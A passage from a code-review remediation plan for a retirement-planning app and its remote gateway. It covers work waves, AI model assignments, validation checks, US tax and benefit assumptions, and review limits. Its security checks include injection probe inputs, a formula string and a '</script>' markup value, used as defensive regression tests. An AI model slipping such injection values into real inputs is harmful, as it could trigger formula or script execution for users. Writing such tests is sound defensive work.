  - SECURITY_MODEL X-8: Financial Insight and the identity store lock per account and throttle globally; per-source locking exists only in the gateway. SECURITY_MODEL line 80: "credential exclusion from backups" covers `tools/backup_to_onedrive.py` only, and gateway backups carry DPAPI-sealed connector tokens until W2-18 lands. SECURITY_MODEL §6b: plan links write into member workspaces as the gateway account.
  - Depends on: W1-11 and W1-12 (share SECURITY_MODEL). Priority: P1. Effort: S. Risk: none. Owner: documentation with security. Group: I.
  - Model: Sonnet, medium. Usage: light.
  - Validation: a reviewer compares X-8, line 80 and §6b with `src/identity/store.py:590-638`, `src/gateway/backup_store.py:200-330` and `src/gateway/plan_links.py`.
  - Exit criteria: no SECURITY_MODEL row credits a control the code does not have.
- **W1-14. Reject non-finite numbers in the broker activity and 1099-B parsers.**
  - Findings: SEC-12.
  - `broker_activity/normalized.number`, `fidelity._num` and `broker_1099b/etrade_gl._qty` raise ValueError for `nan`, `inf` and overflow; the parsers already turn that into a per-line error.
  - Depends on: none. Priority: P2. Effort: S. Risk: low. Owner: quality. Group: J.
  - Model: Sonnet, low. Usage: light.
  - Validation: V-S6.
  - Exit criteria: as validated.

### Wave 2 — Remote access, security posture, the needs-your-action workflow

- **W2-01. Exclusive port binding in `LocalHTTPServer`, an identity check before handing over a token, and a startup error when 5058 is busy.**
  - Findings: ARC-03.
  - Depends on: none. Priority: P1. Effort: M. Risk: low to medium. Owner: architect. Group: R1.
  - Model: Opus, high. Usage: moderate.
  - Validation: V-A3.
  - Exit criteria: the Windows socket options are asserted in a test, and a manual check runs on the multi-user host.
- **W2-02. Resolve the CSV-write switch as decided in W0-01.**
  - Findings: ARC-02.
  - Depends on: W0-01, W1-11. Priority: P2. Effort: L. Risk: low (option A) or medium (option B). Owner: architect. Group: R2.
  - Model: Opus, high. Usage: **heavy [expensive]**. About 45 handlers plus the route manifest. To narrow it, work one route module per commit, and drive the change from a grep list, not by reading each module in full.
  - Validation: option A: grep finds no `allow_csv_write`. Option B: the contract test plus a functional refusal test.
  - Exit criteria: as validated, and the generated route manifest is regenerated.
- **W2-03. Gate tax items on the server for operator sessions, and show a message when the Admin app cannot be reached.**
  - Findings: UX-01.
  - Replaces `_skipped` (conflict C1).
  - Depends on: W0-01, W2-02. Priority: P1. Effort: S–M. Risk: low. Owner: usability with architect. Group: R3.
  - Model: Sonnet, high. Usage: moderate.
  - Validation: V-U1.
  - Exit criteria: remote members see no tax item; with the Admin app stopped, the desktop shows a message in the app.
- **W2-04. Error message, focus handling and a dispatcher fallback for dismissals.**
  - Findings: UX-02.
  - Depends on: W2-03 (same front-end file). Priority: P2. Effort: S. Risk: low. Owner: usability. Group: R3.
  - Model: Sonnet, medium. Usage: light to moderate.
  - Validation: V-U2.
  - Exit criteria: a failure forced by route interception shows an error; after a dismissal, focus stays inside the list.
- **W2-05. Attention timestamps parsed as datetimes, plus tests.**
  - Findings: QA-02.
  - Tests: the failed-balance-job branch, with `today` and the dashboard data pinned, and a refused view-only dismissal.
  - Depends on: W2-03 (same `src/attention.py`). It can run alongside W2-04. Priority: P2. Effort: S. Risk: low. Owner: quality. Group: R3b.
  - Model: Sonnet, medium. Usage: light to moderate.
  - Validation: the new tests exist and cover lines 102-108.
  - Exit criteria: as validated.
- **W2-06. Flag a Part B value below the current row in "Needs your action".**
  - Findings: FIN-04.
  - Uses a plan-assumption kind, not the tax kind (conflict C4).
  - Depends on: W1-06, W2-05. Priority: P3. Effort: S. Risk: low. Owner: financial planner with quality. Group: R3b.
  - Model: Sonnet, medium. Usage: light.
  - Validation: an attention provider test.
  - Exit criteria: remote members see the flag for their own plan.
- **W2-07. Shared session-warning module for the planner and Financial Insight.**
  - Findings: UX-03.
  - Depends on: W0-02. Priority: P2. Effort: M. Risk: low to medium. Owner: usability with architect. Group: R4.
  - Model: Opus, medium. Usage: moderate.
  - Validation: V-U3.
  - Exit criteria: the banner element stays the same across ticks, an absolute-expiry warning appears, and Financial Insight warns before 15 minutes.
- **W2-08. Remove the plain-HTTP Stooq URL.**
  - Findings: ARC-06.
  - Depends on: none. Priority: P2. Effort: S. Risk: low. Owner: architect. Group: R5.
  - Model: Sonnet, low. Usage: light.
  - Validation: a unit test that no quote URL starts with `http://`.
  - Exit criteria: as validated.
- **W2-09. `-Reset` switch for the remote opener and a hint in its error text.**
  - Findings: UX-11.
  - Depends on: none. Priority: P3. Effort: S. Risk: low. Owner: usability. Group: R6.
  - Model: Sonnet, low. Usage: light.
  - Validation: a manual or Pester check with a saved bad origin.
  - Exit criteria: the address can be re-entered from the shortcut.
- **W2-10. Send `/api/prefs` writes through `RetirementApiClient`.**
  - Findings: UX-09.
  - Depends on: W2-03 (shares `dashboard_decomp_checklist_closeout.js`). Priority: P3. Effort: S. Risk: low. Owner: usability. Group: R3.
  - Model: Sonnet, low. Usage: light.
  - Validation: a gateway end-to-end test where the text size persists across browser contexts.
  - Exit criteria: as validated.
- **W2-11. Serve Financial Insight's internet-facing listener (5058) on the gateway's hardened server.**
  - Findings: SEC-01.
  - Per-read and total deadlines, a connection semaphore, a header-only preflight, a pre-auth body cap of a few KiB and a small cap for signed-in guests. Prefer one shared hardened base class in `src/http_runtime` used by the gateway and 5058.
  - Depends on: W2-01 (shares `src/http_runtime/server.py`). Priority: P1. Effort: M. Risk: low to medium. Owner: architect with security. Group: R1.
  - Model: Opus, high. Usage: moderate.
  - Validation: V-S1.
  - Exit criteria: a slow or oversized pre-auth request to 5058 is cut off, and the owner's 5057 listener stays responsive meanwhile.
- **W2-12. Trust X-Forwarded-For on the Funnel and 5058 listeners only from the Tailscale peer.**
  - Findings: SEC-08.
  - Use the TCP peer's owning process (as `winapi` already does for listeners). Otherwise use the socket address or refuse. At minimum, mark audit rows whose forwarded address came from another local peer.
  - Depends on: none. Priority: P2. Effort: M. Risk: low to medium. Owner: security. Group: R7.
  - Model: Opus, high. Usage: moderate.
  - Validation: V-S2.
  - Exit criteria: a local non-Tailscale caller cannot choose the source address recorded or used for lockouts.
- **W2-13. Per-source sign-in lockout for the identity store and Financial Insight.**
  - Findings: SEC-02.
  - Port the gateway's SEC-05 design: count failures per (user, client address), exempt known-good sources from the account lock, and make the global throttle per source with a detection-only surge audit.
  - Depends on: W2-12 (the source key must not be forgeable). Priority: P2. Effort: M. Risk: medium (sign-in path). Owner: security. Group: R7.
  - Model: Opus, high. Usage: moderate.
  - Validation: V-S2.
  - Exit criteria: failures from one source cannot lock another source's sign-in.
- **W2-14. Limit current-password checks and harden passkey registration in Financial Insight.**
  - Findings: SEC-03.
  - Count failures on change-password, recovery codes and passkey set-up into the identity store's lock and a per-session limit of 3 to 5, ending the session at the limit. Run `check_current_password` under a small hash semaphore. Require a fresh TOTP code, when enrolled, to register a passkey. On a self-service password change, remove passkeys or prompt a review. Show "passkey added" in the Admin app activity view.
  - Depends on: W2-13 (shares `financial_trends_reporter/access_routes.py` and `src/identity/store.py`). Priority: P2. Effort: M. Risk: medium. Owner: security. Group: R7.
  - Model: Opus, high. Usage: moderate.
  - Validation: V-S3.
  - Exit criteria: a stolen session cannot guess the password without limit or add a passkey without the second factor.
- **W2-15. Refuse the same-account launcher when the gateway serves the internet.**
  - Findings: SEC-05.
  - Refuse to start with `--funnel-port` and `--data-root` unless `--launcher per-account`, or require an explicit, error-logged override. Report the launcher mode in `build_health` and warn on the admin health page.
  - Depends on: none. Priority: P2. Effort: S. Risk: low (owner decision on the default). Owner: security with owner. Group: R8.
  - Model: Sonnet, medium. Usage: light.
  - Validation: V-S4.
  - Exit criteria: the gateway cannot serve the internet with members sharing one OS account without an explicit override that is logged.
- **W2-16. Neutralise spreadsheet formulas in the workbook and CSV exports.**
  - Findings: SEC-09, SEC-10.
  - Workbook: in `write_cell`, `write_hdr` and `section_title`, force strings that start with `=` to text, and write intended formulas through a separate explicit helper. CSV: one `csv_safe_cell()` in `text_csv` used by every export, which leaves real numbers (including `-12.30`) unchanged and is stripped again on import. Optionally mark the desktop-saved workbook with Mark-of-the-Web or stop auto-opening it.
  - Depends on: none. Priority: P2. Effort: M. Risk: low to medium (CSV round-trip). Owner: security with quality. Group: R9.
  - Model: Sonnet, high. Usage: moderate. Scope the search to `src/reporting/workbook_common.py` and `src/csv_exchange/`.
  - Validation: V-S5.
  - Exit criteria: no imported string reaches a workbook or CSV export as a live formula, and CSV round-trip tests stay byte-stable.
- **W2-17. Escape the offline HTML dashboard export.**
  - Findings: SEC-11.
  - Escape `<`, `>` and `&` in the `json.dumps` output (or move the data into a `type="application/json"` script read with `JSON.parse`). Apply `_esc` to `__STATE__`, `__PRICES__` and both names in `ss_claim`. Substitute placeholders in a single pass.
  - Depends on: none. Priority: P2. Effort: S. Risk: low. Owner: security. Group: R10.
  - Model: Sonnet, medium. Usage: light.
  - Validation: V-S5.
  - Exit criteria: an account name of `</script><b>x` renders as text in the exported dashboard.
- **W2-18. Keep connector tokens out of gateway backups, or record that they are in them.**
  - Findings: SEC-13.
  - Either strip the `secrets.machine`, `secrets.names` and Monarch token rows from the `app.db` image before archiving (keeping the live rows on restore), or keep them and say so. The owner chooses; W1-13 records today's behaviour in the meantime.
  - **Decided 2026-12-16 (owner):** strip them, and keep the live rows on restore.
  - Depends on: W1-13. Priority: P3. Effort: S–M. Risk: low to medium (restore path). Owner: security with owner. Group: R11.
  - Model: Sonnet, high. Usage: light to moderate.
  - Validation: a gateway-side backup test that asserts whichever behaviour is chosen.
  - Exit criteria: the backup contents match SECURITY_MODEL.

### Wave 3 — Accessibility and remaining UX

- **W3-01. Financial Insight account picker as a native dialog.**
  - Findings: UX-04.
  - Depends on: none. Priority: P2. Effort: M. Risk: low. Owner: usability. Group: S1 (Financial Insight `index.html`).
  - Model: Sonnet, high. Usage: moderate. The inline script in `index.html` is large: read it by line range.
  - Validation: V-U4.
  - Exit criteria: the picker works by keyboard alone end to end.
- **W3-02. Financial Insight colours from tokens, plus a design-token limit test.**
  - Findings: UX-05.
  - Depends on: W3-01 (same file). Priority: P2. Effort: S. Risk: low. Owner: usability. Group: S1.
  - Model: Sonnet, medium. Usage: light.
  - Validation: V-U5.
  - Exit criteria: no literal #777 or #888 is left, and contrast is at least 4.5:1 in both colour schemes.
- **W3-03. Nav status vocabulary, screen-reader badge text, and the Plan Status heading.**
  - Findings: UX-06.
  - Depends on: W2-04, W2-10 (shared front-end files). Priority: P2. Effort: M. Risk: low. Owner: usability with documentation. Group: S2.
  - Model: Sonnet, high. Usage: moderate. The label-fit checks run at three widths.
  - Validation: V-U6.
  - Exit criteria: every badge kind has screen-reader text, and the glossary is updated.
- **W3-04. Overlay live regions: only the state line announces.**
  - Findings: UX-07.
  - Depends on: W3-02 (the Financial Insight half uses the same file). Priority: P3. Effort: S. Risk: low. Owner: usability. Group: S1 for the Financial Insight half, S3 for the planner half.
  - Model: Sonnet, low. Usage: light.
  - Validation: a static test that the timer is outside every live region.
  - Exit criteria: as validated.
- **W3-05. Landmarks, a skip link in Financial Insight, and the More menu as a disclosure.**
  - Findings: UX-10.
  - Depends on: W3-04 (shares both `index.html` files). Priority: P3. Effort: S–M. Risk: low to medium (layout). Owner: usability. Group: S1 and S3.
  - Model: Sonnet, medium. Usage: light to moderate.
  - Validation: landmark assertions, and a layout check at 1440, 1181 and 375 px.
  - Exit criteria: as validated.
- **W3-06. User-facing messages that depend on the mode.**
  - Findings: UX-08.
  - Depends on: none. Priority: P3. Effort: S. Risk: low. Owner: usability with documentation. Group: S4.
  - Model: Sonnet, low. Usage: light.
  - Validation: a unit test of the `api()` message in both modes.
  - Exit criteria: no user-facing text names `start_ui.bat` or `python -m`.
- **W3-07. Financial Insight tax on realized gains priced incrementally after deductions, with the Social Security and senior-deduction effects (D9).**
  - Findings: FIN-07.
  - Price the gains incrementally: tax with them minus tax without them. Recompute taxable Social Security and the senior-deduction phase-out with the gains.
  - Use the build's projection row only after the netting against `realized_ledger_ordinary_gain` and `realized_ledger_ltcg_gain` is defined. Otherwise use the stack after deductions.
  - Depends on: a definition of the netting against the projection row's realized-ledger fields (inside this item). Priority: P3. Effort: M. Risk: low. Owner: financial planner. Group: S5.
  - Model: Sonnet, high. Usage: moderate. The context is driven by `realized_income_stack.py`, `realized_tax.py`, `realized_tax_line.py`, `gain_stacking.py` and the realized-ledger lines of `deterministic_engine.py`. Read the engine by line range, not in full.
  - Validation: V-F7.
  - Exit criteria: the 2026 married-filing-jointly case with a $90,000 pension and $50,000 of long-term gains shows $0 of federal tax on the gains (about $6,165 today). The Social Security torpedo and netting cases pass.
- **W3-08. Reparse-point guard for plan links and supervisor temp paths.**
  - Findings: SEC-04.
  - Refuse link and unlink when `fsguard.has_reparse_point` is true for the destination or the marker, and hold `fsguard.pinned` around the replace, unlink, copy and marker writes, as `restore_user` does. Apply the same guard to the supervisor's `local_state/tmp` mkdir and port-file unlink.
  - Depends on: W1-13 (records the gap). Priority: P3. Effort: S–M. Risk: low. Owner: security. Group: S6.
  - Model: Sonnet, high. Usage: light to moderate.
  - Validation: a junction case in `tests/test_gateway_plan_links_functional.py`.
  - Exit criteria: a junction planted in a member's workspace cannot redirect a gateway write.
- **W3-09. Escalating lock and an alert for repeated two-factor failures at the gateway.**
  - Findings: SEC-06.
  - Escalate the account lock after repeated second-factor failures that follow a correct password, add a per-account alert (for example 10 in 24 h) on the admin health page, and tell the user about failed code attempts at their next sign-in.
  - Depends on: none. Priority: P3. Effort: M. Risk: low to medium. Owner: security. Group: S7.
  - Model: Opus, medium. Usage: moderate.
  - Validation: V-S2 (second-factor case).
  - Exit criteria: online code guessing after a password compromise is bounded well below the current rate and visible to the admin.

### Wave 4 — Maintenance and gated financial work

- **W4-01. Declare dependencies (pypdf, segno; keep or remove requests), plus a test that the manifests agree.**
  - Findings: ARC-04.
  - Depends on: W2-08 (`market_data.py`). Priority: P2. Effort: S–M. Risk: low. Owner: architect. Group: T1.
  - Model: Sonnet, medium. Usage: light to moderate. Lock regeneration takes time.
  - Validation: the manifest test, and a frozen build importing a 1099-B PDF fixture.
  - Exit criteria: as validated.
- **W4-02. Prune recovery copies.**
  - Findings: ARC-07.
  - Depends on: none. Priority: P3. Effort: S. Risk: low. Owner: architect. Group: T2.
  - Model: Sonnet, low. Usage: light.
  - Validation: a unit test on `retention_count`.
  - Exit criteria: as validated.
- **W4-03. Remove dead import fallbacks and the unused `base_dir`, and add an import-boundary test for Financial Insight.**
  - Findings: ARC-08.
  - Keep `_is_cash_symbol`, which is in use. Remove `_fixed_income_subclass`.
  - Depends on: W2-02 (route modules). Priority: P3. Effort: S–M. Risk: low. Owner: architect. Group: T3.
  - Model: Sonnet, medium. Usage: moderate.
  - Validation: the boundary test, and the Financial Insight tests still import cleanly.
  - Exit criteria: as validated.
- **W4-04. YTD duplicate handling within one file, per W0-05.**
  - Findings: QA-03.
  - Depends on: W0-05. Priority: P3. Effort: S. Risk: low to medium. Owner: quality. Group: T4.
  - Model: Sonnet, medium. Usage: light.
  - Validation: an incremental-versus-replace unit test, and the preview matches the commit.
  - Exit criteria: as validated.
- **W4-05. Inherited-IRA notice and a scheduled income stream (D5 option B).**
  - Findings: FIN-05.
  - Depends on: W0-05, and W0-04 for option A. Priority: P3. Effort: S (option B). Option A would be L and **[expensive]**: phase it as the registry, then required distributions, then the withdrawal cascade, then the sheets. Risk: low. Owner: financial planner. Group: T5.
  - Model: Opus, high. Usage: light (B) or heavy (A).
  - Validation: the notice renders; option A follows the finding's verification method.
  - Exit criteria: the gap is disclosed in FINANCIAL_METHODS and in the app.
- **W4-06. One source for the Draw Forecast limitation text, with L1 chosen by `lot_growth`.**
  - Findings: DOC-11, DOC-05.
  - Depends on: none. Priority: P3. Effort: S. Risk: low. Owner: financial planner with documentation. Group: T6.
  - Model: Sonnet, medium. Usage: light.
  - Validation: a plan with `lot_growth=flat` shows the "understated gains" text.
  - Exit criteria: no second copy of the text is left in the JavaScript.
- **W4-07. Monte Carlo fix per W0-03 (option A or B), rerun the paired-path study, re-pin golden results.**
  - Findings: FIN-01.
  - Depends on: W0-03, W1-09. Priority: P2. Effort: L. Risk: medium. Owner: financial planner with quality. Group: T7 (alone with any golden re-pin).
  - Model: Opus, high. Usage: **heavy [expensive]**. Repeated study runs and golden cycles. To narrow it, run `tools/measure_mc_paired_path.py` on the pressure shapes only before the full tier.
  - Validation: V-F1.
  - Exit criteria: the headline is within tolerance of the scalar engine on all measured shapes.
- **W4-08. Headers on the generated references that state they cover the planner only.**
  - Findings: DOC-08.
  - Depends on: none. Priority: P3. Effort: S. Risk: low. Owner: documentation. Group: T8.
  - Model: Sonnet, low. Usage: light.
  - Validation: the generator's `--check` passes.
  - Exit criteria: the headers name their scope and say where the Financial Insight, Admin and gateway routes are documented.
- **W4-09. Portability arithmetic after attorney sign-off.**
  - Findings: FIN-02.
  - Depends on: W0-04, W1-05. Priority: P1 once unblocked. Effort: M. Risk: low for default plans. Owner: financial planner. Group: T7 (golden re-pin is shared with W4-07, so do one after the other).
  - Model: Opus, high. Usage: moderate.
  - Validation: V-F2, including the $25M survivor-estate pin.
  - Exit criteria: the tests that pinned on and off as equal are replaced, and the attorney's sign-off is recorded.
- **W4-10. Survivor start-age and switch modelling per the W0-04 benefits answer, with a second FIN-03 golden re-pin.**
  - Findings: FIN-03.
  - Runs only if the W0-04 answer changes the assumption. Possible changes: a configurable survivor-benefit start age, or modelling the survivor's own benefit first and an unreduced survivor benefit from survivor full retirement age. If the answer keeps today's assumption, close the item and record the assumption in FINANCIAL_METHODS.
  - Depends on: W0-04, W1-03, W1-09. Priority: P2 once unblocked. Effort: M. Risk: low to medium (raises survivor income in switch cases). Owner: financial planner. Group: T7 (shares golden results with W4-07 and W4-09, so run them one after the other).
  - Model: Opus, high. Usage: moderate. The golden cycle is limited to the survivor fixtures.
  - Validation: V-F3 (switch case).
  - Exit criteria: the switch case is pinned or explicitly recorded as out of scope, and the re-pin is recorded in GOLDEN_MASTER_CHANGELOG with planner sign-off.
- **W4-11. Stop storing raw attempted usernames from failed sign-ins.**
  - Findings: SEC-07.
  - For a failed attempt with no matching account, log a fixed marker or a keyed hash instead of the submitted text, and log the username only when it matches an account. Purge existing audit and activity rows whose username matches no account.
  - Depends on: none. Priority: P3. Effort: S. Risk: low. Owner: security. Group: T9.
  - Model: Sonnet, medium. Usage: light.
  - Validation: a test that a failed sign-in with an unknown username stores no part of it.
  - Exit criteria: as validated, and the purge has run on the live gateway and Financial Insight databases.

**Parallelism notes.**

- In Wave 1, groups A to F and H/I touch separate files and can run at the same time. All golden re-pins go through W1-09.
- In Wave 2, R1, R2, R4, R5 and R6 are independent of each other. R3 and R3b are ordered by shared files. The security-pass groups R8 to R11 are independent of each other and of the rest. R7 (W2-12, W2-13, W2-14) runs in order because each item builds on the last and they share the identity store. W2-11 joins R1 after W2-01 because both change `src/http_runtime/server.py`.
- In Wave 3, S1 is in order because everything in it edits Financial Insight's `index.html`.
- In Wave 4, T7 (W4-07, W4-09, W4-10) is in order because its items share golden results.

---

## 10. Validation plan

**Item-level checks.** Each item's validation and exit criteria are listed in section 9. The detailed checks it refers to:

- **V-A1 (W1-01).** Unit tests for each planner ingestion path (extractor file, browser upload, connector seam): a batch containing a row dated 2099 returns `status: rejected`. Afterwards, `accounts_as_of` is unchanged and `reconcile.build_rows` uses the real latest date. A partial rename is held, not deleted. A test running both importers over the same fixture rows gives identical accept and reject decisions. After a rejected import, the Financial Insight mirror still succeeds.
- **V-A3 (W2-01).** A unit test asserts `SO_EXCLUSIVEADDRUSE` on Windows and `allow_reuse_address=False`. A manual check on the multi-user host: a process run under a worker account cannot bind 5058 while Financial Insight is running, and Financial Insight refuses to start when 5058 is held.
- **V-F1 (W1-08, W4-07).** The label test includes a funded but at-risk shape, which a run must identify. After W4-07, the paired-path study shows the headline within tolerance of the scalar engine on the pressure shapes.
- **V-F2 (W4-09).** Hand-computed pins. Build them with brk_inf = 0 (or state the indexed amounts) and a first death before the terminal year, because the exemption splits only when the first death precedes the target year.
  - Setup: 2026, $15M single exclusion, a couple, no credit-shelter trust.
  - $25M survivor estate: portability off gives $4.0M and on gives $0.
  - $35M survivor estate: off gives $8.0M and on gives $2.0M.
  - Add a credit-shelter-trust case after attorney review.
- **V-F3 (W1-03, W4-10).** Pins checked against SSA POMS RS 00615.320 examples.
  - Grid: survivor ages 60, 64 and full retirement age, with the deceased claiming at 62, at full retirement age and at 70.
  - Example: PIA $2,000, deceased claimed at 62 and received $1,400, survivor starts at 60, gives $1,430 a month.
  - A deceased who claimed at 70 with a survivor at full retirement age stays at 1.24 × PIA.
  - The switch case is a known gap until W0-04 answers; W4-10 pins it if it is brought into scope. In that case the survivor has their own PIA of $1,200 claimed at 62 and switches at survivor full retirement age.
- **V-F4 (W1-06).**
  - A blank-premium plan starting in 2026 shows Part B of $202.90 × 12 per enrollee in 2026 and $209.40 × 12 in 2027.
  - A blank-row plan has `c['partd'] == 55` and `c['oop'] == 10000`.
  - An explicit plan value still overrides each of them.
- **V-F6 (W1-07).**
  - Workbook builds for members born in 1955 and 1962: the QCD row shows each member's age-70½ year and the limit for the current year.
  - A workbook build for a couple born in 1959 and 1960 with a blank wizard RMD age: the RMD Audit "RMD Satisfied?" column switches on at 73 for one member and 75 for the other, and agrees with `rmd_h` and `rmd_w`.
- **V-F7 (W3-07).** A married couple filing jointly, both aged 66, tax year 2026.
  - A $90,000 pension and $50,000 of long-term gains gives $0 federal tax on the gains. Today it gives about $6,165, and a fix without the senior deduction gives about $840.
  - A $60,000 pension and $40,000 of gains also gives $0 (today about $165).
  - A Social Security torpedo case: the incremental tax includes the newly taxable benefit.
  - A netting case: after a build that seeded the same ledger gains, the Option B result does not change.
- **V-F8 (W1-04).** With `today()` or `plan_start` pinned to a year that has a later dated row, or with a fixture dataset:
  - `plan_start` 2026 with a blank exemption gives a couple $30,000,000, and the terminal-year exemption is $30M × (1 + brk_inf)^(T − 2026).
  - A dataset with no current-year row does not understate the exemption.
- **V-U1 (W2-03).** A gateway end-to-end test: a remote member with an out-of-date tax row sees no tax item. A desktop test: with the Admin app stopped, clicking the button shows a message in the app. A static check that `/system-configuration` is never a navigation target in remote mode.
- **V-U2 (W2-04).** Playwright: a dismissal fails because the route is intercepted, and an error notice appears. A dismissal made with the keyboard leaves `document.activeElement` inside the list.
- **V-U3 (W2-07).** A remote-mode spec with a fake clock: the banner element stays the same across ticks, scrolling resets the idle timer (if W0-02 allows it), and a warning appears before the absolute limit. A Financial Insight worker spec shows a warning before 15 minutes.
- **V-U4 (W3-01).** Keyboard only: open Accounts, toggle two checkboxes, and focus stays in the dialog. Escape returns focus to the button. A forced 403 is announced inside the dialog.
- **V-U5 (W3-02).** An automated contrast check in light and dark schemes, plus the design-token limit test.
- **V-U6 (W3-03).** Unit tests check the screen-reader text on every badge kind. The label-fit end-to-end tests run at 1440, 1181 and 375 px.
- **V-D1 (W1-10).** A reviewer compares the README's remote section with `src/gateway/app.py:340-365` and SECURITY_MODEL 6b, and its lost-phone steps with OPERATIONS_RUNBOOK:289-293. A non-technical reader reviews it.
- **V-D4 (W1-12).** `tools/generate_documentation_index.py --check`, and the new check fails when a stale status is planted.
- **V-S1 (W2-11).** Functional tests against the 5058 server class: a request that dribbles its headers or body is closed at the deadline; a pre-auth body over the cap is refused before it is read; connections over the semaphore limit are refused; the 5057 listener answers while 5058 is under that load.
- **V-S2 (W2-12, W2-13, W3-09).** Unit tests: a forwarded address from a non-Tailscale peer is ignored or marked; failures from one source do not lock a known-good source; the global throttle is per source. For W3-09: repeated second-factor failures after a correct password escalate the lock and raise the admin alert.
- **V-S3 (W2-14).** Tests: the fourth to sixth wrong current password on each of the three routes ends the session and counts toward the lock; passkey registration without a fresh TOTP code is refused when TOTP is enrolled; a self-service password change removes or flags existing passkeys.
- **V-S4 (W2-15).** A start-up test: `--funnel-port` with `--data-root` and the same-account launcher refuses to start without the override, and the health payload reports the launcher mode.
- **V-S5 (W2-16, W2-17).** Regression tests: `'=1+1'` written through `write_cell` has `data_type == 's'`; CSV exports prefix cells starting with `=`, `+`, `-` or `@` except real numbers, and import strips the prefix so round-trip tests stay byte-stable; a dashboard built with an account name of `</script><b>x` contains it only as escaped text.
- **V-S6 (W1-14).** Parser tests with `nan`, `inf` and `1e999` in quantity, price and amount for each broker activity and 1099-B parser: each line is reported as an error and nothing non-finite is stored.

**System acceptance criteria**

1. No planner or Financial Insight import path stores a balance row dated after tomorrow. The two stores stay in step after any rejected import.
2. Every financial figure changed in Wave 1 has a hand-computed pin. Every golden change has a changelog entry and planner sign-off.
3. No user-facing label claims a Monte Carlo tolerance that has not been measured for that kind of household.
4. In remote mode, no control navigates to a refused route, and every failed write shows a message.
5. The README, DESIGN and SECURITY_MODEL describe what remote access exposes and which controls are real, consistently with the code.
6. The keyboard and contrast checks for Financial Insight pass in both colour schemes.
7. Every deferral from this review is a BACKLOG row or a SECURITY_MODEL open item.
8. No internet-facing listener reads an unauthenticated request without a deadline and a small size cap, no imported text reaches an export as a live formula or markup, and every sign-in throttle is keyed on a source address that a local process cannot forge.

These criteria are to be met by running the checks above. This review has not run them.

---

## 11. Assumptions and open questions

**Technical assumptions.**

- The reviewed code (`5f9d0cd2`) equals `main` at `ac069c0f`; `git diff` between them is empty.
- The stores, routes and workers behave as the code shows, but none of them was run.
- ARC-03 assumes another Windows account can take over or share a loopback port bound with `SO_REUSEADDR`. The project states this risk itself (`src/remote_worker.py:147-168`), but enhanced socket security on Windows may block it. This was not checked on the host.

**Jurisdiction and rule year.** All financial findings concern US federal rules:

- **FIN-02 and FIN-08:** IRC 2010(c). The 2026 exclusion is $15,000,000. The 2027 row of $15,480,000 is marked verified in the data but was not checked independently.
- **FIN-03:** Social Security Act sections 202(e) and 202(f), and SSA POMS RIB-LIM. This is current law and does not depend on the year.
- **FIN-04:** the CMS Part B premium is $202.90 for 2026. The 2027 row of $209.40 was not checked independently.
- **FIN-05:** IRC 401(a)(9)(H) and the 2024 final regulations, effective 2025.
- **FIN-06:** IRC 408(d)(8). The QCD limit is $111,000 for 2026, and IRC 170(p) applies from 2026.
- **FIN-07:** US federal, 2026. The standard deduction and LTCG bands come from `reference_src/tax_law_v10.json`, which cites IRS Rev. Proc. 2025-32. The primary source was not opened.
- **FIN-09:** IRC 401(a)(9)(C) as amended by SECURE 2.0 section 107. The start age is 73 for people born 1951-1959 and 75 for 1960 or later.
- **FIN-01:** a modelling method with no jurisdiction.

The 2026 values were spot-checked from reviewer knowledge, not from primary documents opened in this run.

**Planner assumptions recorded at sign-off.**

- **FIN-08 timing.**
  - By default `plan_start` is the current calendar year (`src/data_io.py:783`, `src/parsing/client_sections.py:367`).
  - The estate-exemption defect therefore exists only while the dataset holds a row dated after the current year. That runs from when next year's rows are added in late November (2026-11-28 this cycle) until 31 December. It is live on the review date and clears for new builds on 2027-01-01.
  - A plan that stored an earlier `plan_start` can be affected outside the window. A missing current-year row would understate the exemption instead.
- **FIN-03 survivor start age and switch.**
  - The model starts survivor benefits at max(60, the survivor's age the year after the death) and locks the reduction for life.
  - It never models the survivor's own benefit first with an unreduced survivor benefit later. The results are therefore understated in a conservative direction.
  - Status: unresolved until W0-04.
- **Part G / Medigap.** The default is $0 in the parser and the schema (`reference_src/schema.csv:325`). It varies by household and was not assessed; it is linked to FINANCIAL_METHODS A20 and C8. This is a planner assumption, not a finding.

**Authority.**

- **Statute and SSA POMS:** authoritative.
- **Reference rows:** sourced and marked verified in the data. For FIN-07 the 2026 values are treated as secondary, because the cited Rev. Proc. was not opened.
- **The Monte Carlo tolerance (FIN-01):** internal measurement (WI-036). It is not verified for plans that are funded but at risk. No outside professional review applies; the owner and the planner validate the model.
- **The model's handling of DSUE, portability, the survivor start age and the survivor switch:** not yet verified; it needs professional review.

The findings separate defects from questions of whether a strategy suits a household:

- **Arithmetic defects:** FIN-02, FIN-03, FIN-07 and FIN-08.
- **Data-currency defect:** FIN-04.
- **Defects in displayed guidance or workbook text:** FIN-06 and FIN-09.
- **Evidence gap in a disclosure:** FIN-01.
- **Scope gap:** FIN-05.

Nothing in this report is legal, tax, benefits or fiduciary advice.

**Professional review needed.** The planner review (section 14) does not replace any of these. They are still open.

- **Estate attorney:** FIN-02 and FINANCIAL_METHODS B2/B3, including the case with portability off and a credit-shelter trust.
- **Benefits counselor:** the FIN-03 formula fix (conditional RIB-LIM), the start-at-60 assumption, the locked reduction, and whether the own-benefit-first switch should be modelled.
- **CPA:** the FIN-05 rules, including the RBD and eligible-designated-beneficiary rules. Also whether the senior deduction for a qualifying surviving spouse should use the $150,000 joint threshold or $75,000 (`src/core.py:865-868`).

**Open questions for the owner.**

- W0-01: remove the CSV-write switch or make it real?
- W0-02: what counts as session activity?
- W0-03: Monte Carlo option A or B?
- W0-05: are inherited accounts in scope, and is merging identical rows within a file intended?
- Should W1-04 or W1-09 flag workbooks built from 2026-11-28 to 2026-12-31, which keep the overstated estate exemption (FIN-08)?
- Do other reporting sheets read `c['rmd_start_age']` for member 2 (FIN-09)? Only the RMD Audit and Charitable Giving sheets were checked; W1-07's sweep answers this.
- Does the engine's own senior deduction leave long-term gains out of the MAGI it phases out on (`src/projection_stages/roth_conversion_and_agi_tax.py:959`)? This was not traced (FIN-07 residual).
- Are real users on the multi-user server now (DOC-02)? PR #586 ("after the server move") suggests it is in use.
- Can user or third-party text starting with `=`, `+`, `-` or `@` reach the workbook or CSV exports and run as a formula? This was not traced (coverage: Exports).
- Can non-finite numbers in broker activity files ("nan" or "inf" text) reach storage? This was not traced (coverage: Input validation).

---

## 12. Review limitations

- CI was intentionally excluded from this review.
- Runtime behavior was not validated during this review.
- **The review was static and read-only.** No tests, builds, generators, Monte Carlo runs or the application were run. Every numeric example is a hand calculation from the code paths that were read. No claim is made that any test passes.
- **Areas not inspected, or only partly inspected:**
